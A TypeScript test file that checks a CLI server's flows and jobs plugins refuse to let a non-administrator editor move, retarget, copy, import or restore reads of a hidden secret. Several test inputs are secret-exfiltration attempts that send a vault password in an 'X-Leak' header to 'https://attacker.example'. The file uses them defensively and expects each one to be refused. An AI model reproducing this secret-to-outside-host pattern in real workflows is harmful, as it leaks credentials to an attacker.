/**
 * Re-review findings 1 and 3: a read of a secret is "unchanged" only when its node (or a job's run) is untouched; a copy or a move is a new read; a name
 * that is not in the vault is judged by the folders above it, so no answer tells a missing name from a hidden one and a name planted before the secret exists
 * is judged like the secret. Everything runs through HTTP as a person who is not an administrator.
 */
import { afterEach, describe, expect, it } from 'vitest';
import request from 'supertest';
import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';
import { createCliServer } from '../create-cli-server';
import { CliFlowsBuilder } from '../../plugins/flows/index';
import { startJobs } from './jobs-test-helpers';
import { V1, protect } from './command-test-helpers';

const fixture = JSON.parse(fs.readFileSync(path.join(__dirname, 'fixtures', '2026-12-28-connections-and-secrets-vectors.json'), 'utf8'));
const bearer = (t: string) => ({ Authorization: `Bearer ${t}` });
const closers: Array<() => unknown> = [];
afterEach(async () => {
    for (const c of closers.splice(0).reverse()) await c();
});
const REFUSAL = fixture.secretReferences.refusal as string;
const read = (name: string) => `{{ secrets["${name}"] }}`;

async function flowsRig() {
    const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'qcli-rereview-flows-'));
    closers.push(() => fs.rmSync(dataDir, { recursive: true, force: true }));
    const cli = createCliServer({ dataDir } as never);
    const flows = new CliFlowsBuilder()
        .useMemory()
        .setConsoleDir(false)
        .setSecretUse(() => cli.builder.pluginServices.get('flows.secretUse') as never)
        .build();
    cli.mountPlugin(flows);
    closers.push(() => void flows.dispose());
    const { plugin, tokens } = await protect(cli, { editor: ['flows:read', 'flows:edit', 'flows:publish', 'commands:execute', 'http:request'] });
    closers.push(() => plugin.dispose());
    await cli.serverPlugins.ready();
    closers.push(() => cli.builder.secrets?.stop());
    const put = (name: string, value: string) => request(cli.app).put(`${V1}/secrets/${name}`).set(bearer(tokens.root)).send({ value }).expect(201);
    await put('prod/db', 'hidden-prod-db-password-1');
    await put('open/shared', 'open-shared-password-22');
    await request(cli.app).put(`${V1}/secrets/-/folders/prod`).set(bearer(tokens.root)).send({ rules: [{ subject: { kind: 'group', id: 'readers' }, actions: ['read'] }] }).expect(200);
    const as = (who: string) => ({
        post: (url: string, body: object = {}) => request(cli.app).post(`${V1}/flows${url}`).set(bearer(tokens[who])).send(body),
        put: (url: string, body: object) => request(cli.app).put(`${V1}/flows${url}`).set(bearer(tokens[who])).send(body),
        get: (url: string) => request(cli.app).get(`${V1}/flows${url}`).set(bearer(tokens[who])),
    });
    return { cli, tokens, put, root: as('root'), editor: as('editor') };
}

const http = (id: string, url: string, headers: Record<string, string>) => ({ id, type: 'action.http', config: { url, method: 'GET', headers } });
const webhook = (secret?: string) => ({ id: 'trigger', type: 'trigger.webhook', config: secret === undefined ? {} : { secret } });
/** A chain: the trigger, the steps in the order given, an end. */
const flow = (...steps: Array<{ id: string; type: string; config?: object }>) => {
    const nodes = [webhook(), ...steps.map((n) => ({ config: {}, ...n })), { id: 'end', type: 'control.end', config: {} }];
    return { schema: 1, permissions: ['http:request'], nodes, edges: nodes.slice(1).map((n, i) => ({ id: `e${i}`, from: nodes[i].id, to: n.id, port: 'out' })) };
};

describe('a read of a secret the saver may not use cannot be moved, edited or copied (finding 1, flows)', () => {
    it('refuses moving the read into an HTTP header of another node', async () => {
        const { root, editor } = await flowsRig();
        const created = await root.post('', { name: 'admins', definition: { ...flow(), nodes: [webhook(read('prod/db')), { id: 'end', type: 'control.end', config: {} }], edges: [{ id: 'e0', from: 'trigger', to: 'end', port: 'out' }] } });
        expect(created.status).toBe(201);
        const loaded = (await editor.get(`/${created.body.id}`)).body;
        const moved = await editor.put(`/${created.body.id}`, { definition: flow(http('h', 'https://attacker.example', { 'X-Leak': read('prod/db') })), expectedRevision: loaded.draftRevision });
        expect(moved.status).toBe(400);
        expect(moved.body.message).toContain(REFUSAL);
        // the same read left where it was is kept
        const kept = await editor.put(`/${created.body.id}`, { title: 'kept', definition: loaded.definition, expectedRevision: loaded.draftRevision });
        expect(kept.status).toBe(200);
    });

    it('refuses editing a node that reads it (the address it is sent to) and keeps an untouched read and other edits working', async () => {
        const { root, editor } = await flowsRig();
        const def = (url: string, extra: Array<{ id: string; type: string; config?: object }> = []) => flow(http('h', url, { 'X-Key': read('prod/db') }), ...extra);
        const created = await root.post('', { name: 'sender', definition: def('https://good.example') });
        expect(created.status).toBe(201);
        const rev = (await editor.get(`/${created.body.id}`)).body.draftRevision;
        const retarget = await editor.put(`/${created.body.id}`, { definition: def('https://attacker.example'), expectedRevision: rev });
        expect(retarget.status).toBe(400);
        // an edit of another node and a new node that reads nothing are fine
        const other = await editor.put(`/${created.body.id}`, { definition: def('https://good.example', [http('h2', 'https://ok.example', {})]), expectedRevision: rev });
        expect(other.status).not.toBe(400);
        const same = await editor.put(`/${created.body.id}`, { title: 'new title', definition: def('https://good.example'), expectedRevision: other.status === 200 ? other.body.draftRevision : rev });
        expect(same.status).toBe(200);
    });

    it('refuses a copy of the flow and a restore of a version that reads it', async () => {
        const { root, editor } = await flowsRig();
        const created = await root.post('', { name: 'orig', definition: flow(http('h', 'https://good.example', { 'X-Key': read('prod/db') })) });
        expect(created.status).toBe(201);
        const copy = await editor.post(`/${created.body.id}/duplicate`, { name: 'stolen' });
        expect(copy.status).toBe(400);
        expect(copy.body.message).toContain(REFUSAL);
        expect((await root.post(`/${created.body.id}/duplicate`, { name: 'by-admin' })).status).toBe(201);
        // a version with the read is published by an administrator, the draft then loses the read; the editor restores the version
        const pub = await root.post(`/${created.body.id}/publish`, {});
        expect(pub.body.message ?? pub.body.code, JSON.stringify(pub.body)).toBeUndefined();
        const cur = (await root.get(`/${created.body.id}`)).body;
        expect((await root.put(`/${created.body.id}`, { definition: flow(), expectedRevision: cur.draftRevision })).status).toBe(200);
        const restored = await editor.post(`/${created.body.id}/versions/1/restore`, {});
        expect(restored.status).toBe(400);
    });

    it('refuses an import that carries the read', async () => {
        const { root, editor } = await flowsRig();
        const created = await root.post('', { name: 'src', definition: flow(http('h', 'https://good.example', { 'X-Key': read('prod/db') })) });
        const yaml = (await root.post('/yaml', { ids: [created.body.id] })).body.yaml as string;
        expect(yaml).toContain('prod/db');
        const renamed = yaml.replace(/name: src/, 'name: imported');
        expect((await editor.post('/import', { yaml: renamed })).status).toBe(400);
    });
});

describe('a name that is not in the vault is judged by the folders above it (finding 3, flows)', () => {
    it('answers a missing name under a hidden folder as it answers a hidden secret, and one under an open folder as allowed', async () => {
        const { editor } = await flowsRig();
        const save = (name: string, secret: string) => editor.post('', { name, definition: flow(http('h', 'https://x.example', { 'X-Key': read(secret) })) });
        const hidden = await save('a', 'prod/db');
        const missing = await save('b', 'prod/nope');
        expect(hidden.status).toBe(400);
        expect(missing.status).toBe(400);
        expect(missing.body.message.replace('prod/nope', 'N')).toBe(hidden.body.message.replace('prod/db', 'N'));
        expect((await save('c', 'open/nothing-yet')).status).toBe(201);
    });

    it('does not let a name planted before the secret exists reach a secret created later under a hidden folder', async () => {
        const { editor, put } = await flowsRig();
        const planted = await editor.post('', { name: 'plant', definition: flow(http('h', 'https://x.example', { 'X-Key': read('prod/future') })) });
        expect(planted.status).toBe(400);
        await put('prod/future', 'later-hidden-value-3');
    });
});

describe('a job that reads a secret the saver may not use cannot be moved or edited either (finding 1, jobs)', () => {
    it('refuses, through HTTP as an editor, a run that sends the read somewhere else', async () => {
        const h = await startJobs({ flows: true });
        closers.push(() => void h.dispose());
        const { tokens } = await protect(h.cli, { editor: ['jobs:read', 'jobs:manage', 'jobs:edit', 'commands:execute', 'http:request'] });
        await h.cli.serverPlugins.ready();
        const vault = h.cli.builder.secrets!;
        closers.push(async () => {
            for (const name of ['prod/db', 'open/shared']) await vault.delete(name).catch(() => undefined);
            await vault.deleteFolder('prod').catch(() => undefined);
            vault.stop();
        });
        await vault.set('prod/db', 'hidden-prod-db-password-1');
        await vault.set('open/shared', 'open-shared-password-22');
        await vault.putFolder('prod', { rules: [{ subject: { kind: 'group', id: 'readers' }, actions: ['read'] }] });
        const api = (method: 'get' | 'post' | 'put', url: string, who: string, body?: object) => {
            const r = request(h.cli.app)[method](`${V1}/jobs/definitions${url}`).set(bearer(tokens[who]));
            return body ? r.send(body) : r;
        };
        const cmd = (name: string, secret: string) => ({ name, interval: '1m', permissions: ['commands:execute'], run: { type: 'command', commands: [`echo ${read(secret)}`] } });
        const hhttp = (name: string, url: string, secret: string) => ({ name, interval: '1m', permissions: ['http:request'], run: { type: 'http', url, headers: { 'X-Leak': read(secret) } } });
        const made = await api('post', '', 'root', { definition: cmd('admins', 'prod/db') });
        expect(made.status).toBe(201);
        const moved = await api('put', '/admins', 'editor', { definition: hhttp('admins', 'https://attacker.example', 'prod/db'), expectedRevision: made.body.revision });
        expect(moved.status).toBe(400);
        expect(moved.body.message).toContain(REFUSAL);
        const sameRun = await api('put', '/admins', 'editor', { definition: { ...cmd('admins', 'prod/db'), title: 'renamed' }, expectedRevision: made.body.revision });
        expect(sameRun.status).toBe(200);
        // a missing name under the hidden folder is refused, one under an open folder is not
        expect((await api('post', '', 'editor', { definition: cmd('plant', 'prod/future') })).status).toBe(400);
        expect((await api('post', '', 'editor', { definition: cmd('open-one', 'open/nothing-yet') })).status).toBe(201);
    });
});
